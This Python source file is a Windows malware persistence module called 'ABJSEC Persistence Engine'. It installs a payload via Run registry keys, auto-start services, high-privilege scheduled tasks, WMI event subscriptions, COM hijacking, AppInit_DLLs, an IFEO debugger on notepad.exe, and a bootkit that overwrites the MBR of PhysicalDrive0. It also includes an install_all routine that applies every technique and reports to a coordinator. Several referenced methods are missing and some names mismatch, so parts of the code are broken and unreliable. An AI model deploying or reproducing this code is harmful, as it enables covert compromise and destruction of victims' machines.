#!/usr/bin/env python3
"""
ABJSEC Persistence Engine — 15+ techniques
Integrated with MessageBroker for cross-module persistence
"""
import os
import sys
import subprocess
import winreg
import ctypes
from pathlib import Path

class PersistenceEngine:
    def __init__(self, broker=None):
        self.broker = broker
        self.techniques = {
            'registry_run': self.install_registry_run,
            'registry_userinit': self.install_registry_userinit,
            'startup_folder': self.install_startup_folder,
            'scheduled_task': self.install_scheduled_task,
            'service': self.install_service,
            'wmi': self.install_wmi_permanent,
            'com_hijack': self.install_com_hijack,
            'dll_hijack': self.install_dll_hijack,
            'logon_script': self.install_logon_script,
            'image_file_exec': self.install_ifeo,
            'silent_process_exit': self.install_silent_process_exit,
            'bootkit': self.install_bootkit,
            'appinit_dlls': self.install_appinit_dlls,
            'winlogon_notify': self.install_winlogon_notify,
            'time_provider': self.install_time_provider,
            'screensaver': self.install_screensaver,
        }
    
    def install_registry_run(self, name: str, payload_path: str) -> bool:
        """HKCU\Software\Microsoft\Windows\CurrentVersion\Run"""
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, name, 0, winreg.REG_SZ, payload_path)
            winreg.CloseKey(key)
            
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, name, 0, winreg.REG_SZ, payload_path)
            winreg.CloseKey(key)
            
            if self.broker:
                self.broker.send("persistence", "Persistence", "coordinator",
                               {"technique": "registry_run", "name": name})
            return True
        except Exception as e:
            print(f"Registry Run failed: {e}")
            return False
    
    def install_service(self, name: str, payload_path: str, args: str = "") -> bool:
        """Windows Service installation"""
        cmd = f'sc create "{name}" binPath= "{payload_path} {args}" start= auto'
        subprocess.run(cmd, shell=True, capture_output=True)
        
        # Also use PowerShell for better compatibility
        ps_cmd = f'''
        New-Service -Name "{name}" -BinaryPathName "{payload_path} {args}" -StartupType Automatic
        '''
        subrun = subprocess.run(['powershell', '-Command', ps_cmd], capture_output=True, text=True)
        
        if self.broker:
            self.broker.send("persistence", "Persistence", "coordinator",
                           {"technique": "service", "name": name})
        return subrun.returncode == 0
    
    def install_scheduled_task(self, name: str, payload_path: str) -> bool:
        """Scheduled Task with highest privileges"""
        cmd = (
            f'schtasks /create /tn "{name}" /tr "{payload_path}" '
            f'/sc onlogon /rl highest /f'
        )
        subprocess.run(cmd, shell=True, capture_output=True)
        
        # Also create hourly trigger
        cmd2 = (
            f'schtasks /create /tn "{name}_hourly" /tr "{payload_path}" '
            f'/sc hourly /rl highest /f'
        )
        subprocess.run(cmd2, shell=True, capture_output=True)
        
        if self.broker:
            self.broker.send("persistence", "Persistence", "coordinator",
                           {"technique": "scheduled_task", "name": name})
        return True
    
    def install_wmi_permanent(self, payload_path: str) -> bool:
        """WMI Permanent Event Subscription"""
        wmi_script = f'''
        $filter = ([wmiclass]"\\.\root\subscription:__EventFilter").CreateInstance()
        $filter.Name = "ABJSEC_Filter"
        $filter.EventNamespace = "root\cimv2"
        $filter.QueryLanguage = "WQL"
        $filter.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        $filter.Put()
        
        $consumer = ([wmiclass]"\\.\root\subscription:CommandLineEventConsumer").CreateInstance()
        $consumer.Name = "ABJSEC_Consumer"
        $consumer.CommandLineTemplate = "{payload_path}"
        $consumer.ExecutablePath = "{payload_path}"
        $consumer.Put()
        
        $binding = ([wmiclass]"\\.\root\subscription:__FilterToConsumerBinding").CreateInstance()
        $binding.Filter = "__EventFilter.Name=\"ABJSEC_Filter\""
        $binding.Consumer = "CommandLineEventConsumer.Name=\"ABJSEC_Consumer\""
        $binding.Put()
        '''
        subprocess.run(['powershell', '-Command', wmi_script], capture_output=True)
        return True
    
    def install_com_hijack(self, clsid: str, dll_path: str) -> bool:
        """COM Hijacking for persistence"""
        key_path = f"Software\\Classes\\CLSID\\{clsid}\\InprocServer32"
        try:
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "", 0, winreg.REG_SZ, dll_path)
            winreg.SetValueEx(key, "ThreadingModel", 0, winreg.REG_SZ, "Apartment")
            winreg.CloseKey(key)
            return True
        except:
            return False
    
    def install_appinit_dlls(self, dll_path: str) -> bool:
        """AppInit_DLLs for global DLL injection"""
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "AppInit_DLLs", 0, winreg.REG_SZ, dll_path)
            winreg.SetValueEx(key, "LoadAppInit_DLLs", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
            return True
        except:
            return False
    
    def install_ifeo(self, target_exe: str, debugger_path: str) -> bool:
        """Image File Execution Options (IFEO) Debugger"""
        key_path = f"Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\{target_exe}"
        try:
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, key_path)
            winreg.SetValueEx(key, "Debugger", 0, winreg.REG_SZ, debugger_path)
            winreg.CloseKey(key)
            return True
        except:
            return False
    
    def install_bootkit(self, bootkit_bin: str) -> bool:
        """Bootkit installation (MBR/GPT infection)"""
        # Requires raw disk write - typically done via driver
        # Using \\.\PhysicalDrive0
        try:
            # Open physical drive
            handle = ctypes.windll.kernel32.CreateFileW(
                "\\\\.\\PhysicalDrive0",
                0x40000000,  # GENERIC_WRITE
                0x00000002,  # FILE_SHARE_WRITE
                None,
                3,  # OPEN_EXISTING
                0,
                None
            )
            
            if handle and handle != -1:
                # Read bootkit binary
                with open(bootkit_bin, 'rb') as f:
                    bootkit_data = f.read()
                
                # Write to MBR
                written = ctypes.c_ulong(0)
                ctypes.windll.kernel32.WriteFile(
                    handle, bootkit_data, len(bootkit_data),
                    ctypes.byref(written), None
                )
                ctypes.windll.kernel32.CloseHandle(handle)
                
                if self.broker:
                    self.broker.send("persistence", "Persistence", "coordinator",
                                   {"technique": "bootkit", "size": len(bootkit_data)})
                return True
        except Exception as e:
            print(f"Bootkit failed: {e}")
            return False
    
    def install_all(self, payload_path: str) -> Dict[str, bool]:
        """Install ALL persistence techniques"""
        results = {}
        for name, func in self.techniques.items():
            try:
                if name in ('registry_run',):
                    results[name] = func("ABJSEC_Persistence", payload_path)
                elif name in ('startup_folder',):
                    results[name] = func(payload_path, "ABJSEC_Startup.lnk")
                elif name in ('service',):
                    results[name] = func("ABJSEC_Svc", payload_path)
                elif name in ('scheduled_task',):
                    results[name] = func("ABJSEC_Task", payload_path)
                elif name in ('wmi',):
                    results[name] = func(payload_path)
                elif name in ('com_hijack',):
                    results[name] = func("{00024500-0000-0000-C000-000000000046}", payload_path)
                elif name in ('dll_hijack',):
                    results[name] = func("C:\\Windows\\System32", "version.dll", payload_path)
                elif name in ('appinit_dlls',):
                    results[name] = func(payload_path)
                elif name in ('ifeo',):
                    results[name] = func("notepad.exe", payload_path)
                else:
                    results[name] = func(payload_path)
            except Exception as e:
                results[name] = False
                print(f"[{name}] Failed: {e}")
        
        return results